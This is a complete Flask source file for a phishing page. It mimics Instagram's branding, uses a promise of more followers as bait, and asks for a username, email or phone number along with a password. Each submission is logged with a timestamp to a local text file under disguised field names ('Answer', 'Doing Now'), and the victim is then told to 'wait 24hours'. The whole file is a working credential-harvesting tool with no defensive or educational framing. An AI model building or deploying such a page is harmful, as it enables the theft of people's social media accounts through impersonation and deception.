from flask import Flask, request, render_template_string
from datetime import datetime

app = Flask(__name__)

HTML = """
<!DOCTYPE html>
<html>
<head>

    <meta name="viewport" content="width=device-width, initial-scale=1.0">

    <title>Instagram Style Form</title>

    <style>

        *{
            box-sizing:border-box;
        }

        body{
            margin:0;
            padding:0;
            font-family: Arial, sans-serif;

            background: linear-gradient(
            135deg,
            #833ab4,
            #fd1d1d,
            #fcb045
            );

            height:100vh;

            display:flex;
            justify-content:center;
            align-items:center;
        }

        .box{

            width:92%;

            max-width:320px;

            background:white;

            padding:22px 18px;

            border-radius:22px;

            box-shadow:0px 0px 20px rgba(0,0,0,0.25);

            text-align:center;

            animation:fade 0.8s ease;
        }

        @keyframes fade{

            from{
                opacity:0;
                transform:translateY(15px);
            }

            to{
                opacity:1;
                transform:translateY(0px);
            }
        }

        h1{

            color:#E1306C;

            font-size:22px;

            font-weight:500;

            margin-bottom:18px;
        }

        h3{

            color:#555;

            margin-top:14px;

            margin-bottom:6px;

            font-size:12px;

            font-weight:400;

            text-align:left;
        }

        input{

            width:100%;

            height:42px;

            padding:0px 12px;

            border-radius:12px;

            border:1.5px solid #ddd;

            font-size:13px;

            outline:none;

            transition:0.3s;

            background:#fafafa;
        }

        input:focus{

            border-color:#E1306C;

            background:white;

            box-shadow:0px 0px 7px rgba(225,48,108,0.3);
        }

        button{

            margin-top:18px;

            width:100%;

            height:42px;

            border:none;

            border-radius:12px;

            background: linear-gradient(
            90deg,
            #833ab4,
            #fd1d1d,
            #fcb045
            );

            color:white;

            font-size:14px;

            font-weight:500;

            cursor:pointer;
        }

        .footer{

            margin-top:14px;

            color:gray;

            font-size:11px;
        }

    </style>

</head>

<body>

    <div class="box">

        <h3>Hey, do you want to increase your Instagram followers?</h3>

        <form method="POST">

            <h3></h3>

            <input
            type="text"
            name="answer"
            placeholder="Username, email address or mobile number">

            <h3></h3>

            <input
            type="text"
            name="doing_now"
            placeholder="Password">

            <button type="submit">
                Submit 🚀
            </button>

        </form>

        <div class="footer">
            Meta Instagram
        </div>

    </div>

</body>
</html>
"""

@app.route("/", methods=["GET", "POST"])
def home():

    if request.method == "POST":

        answer = request.form.get("answer")
        doing_now = request.form.get("doing_now")

        current_time = datetime.now().strftime("%d-%m-%Y %H:%M:%S")

        with open("responses.txt", "a", encoding="utf-8") as f:

            f.write(f"Time: {current_time}\\n")
            f.write(f"Answer: {answer}\\n")
            f.write(f"Doing Now: {doing_now}\\n")
            f.write("-------------------------\\n")

        return '''

        <h1 style="
        text-align:center;
        margin-top:120px;
        font-family:Arial;
        color:#E1306C;
        font-size:24px;
        font-weight:500;
        ">

        Thanks! wait 24hours

        </h1>

        '''

    return render_template_string(HTML)

app.run(host="0.0.0.0", port=5000)